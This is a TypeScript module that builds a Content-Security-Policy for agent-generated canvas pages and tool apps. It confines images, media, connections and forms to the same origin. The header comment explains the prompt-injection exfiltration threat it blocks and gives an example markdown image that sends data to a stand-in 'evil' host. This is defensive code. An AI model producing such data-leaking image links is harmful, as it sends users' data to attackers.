// The Content-Security-Policy of canvas pages and tool apps (item 53, docs/PROMPT-INJECTION.md): a page the agent made
// from outside content must not be able to send data out by itself, through a remote image (a markdown
// `![](https://evil/?d=…)`), a fetch, a beacon or a form. Images, media and connections go to this server (same
// origin), data: and blob: only; scripts, styles and fonts load as before. Pages that need more say so:
// - a tool app: "csp": {"img": [...], "connect": [...], "media": [...]} in its manifest (origins);
// - every canvas page and tool app: UPA_CSP_ALLOW, space-separated origins (e.g. "https://images.example.test").
// And the sandbox (item 56, canvasorigin.ts): the page runs in an opaque origin, however it is opened.
import { SANDBOX_CSP } from './canvasorigin.ts';

const ORIGIN = /^(https?|wss?):\/\/[a-z0-9.-]+(:\d+)?$|^(https?|wss?):\/\/\*\.[a-z0-9.-]+$/i;

export type CspAllow = { img?: string[]; connect?: string[]; media?: string[] };

const clean = (l: unknown) => (Array.isArray(l) ? l : []).map(String).filter((o) => ORIGIN.test(o));

export function canvasCsp(extra: CspAllow = {}, sandbox = true): string {
  const env = clean((process.env.UPA_CSP_ALLOW ?? '').split(/\s+/).filter(Boolean));
  const src = (k: keyof CspAllow) => ["'self'", 'data:', 'blob:', ...clean(extra[k]), ...env].join(' ');
  return `img-src ${src('img')}; media-src ${src('media')}; connect-src ${src('connect')}; form-action 'self'${sandbox ? `; ${SANDBOX_CSP}` : ''}`;
}
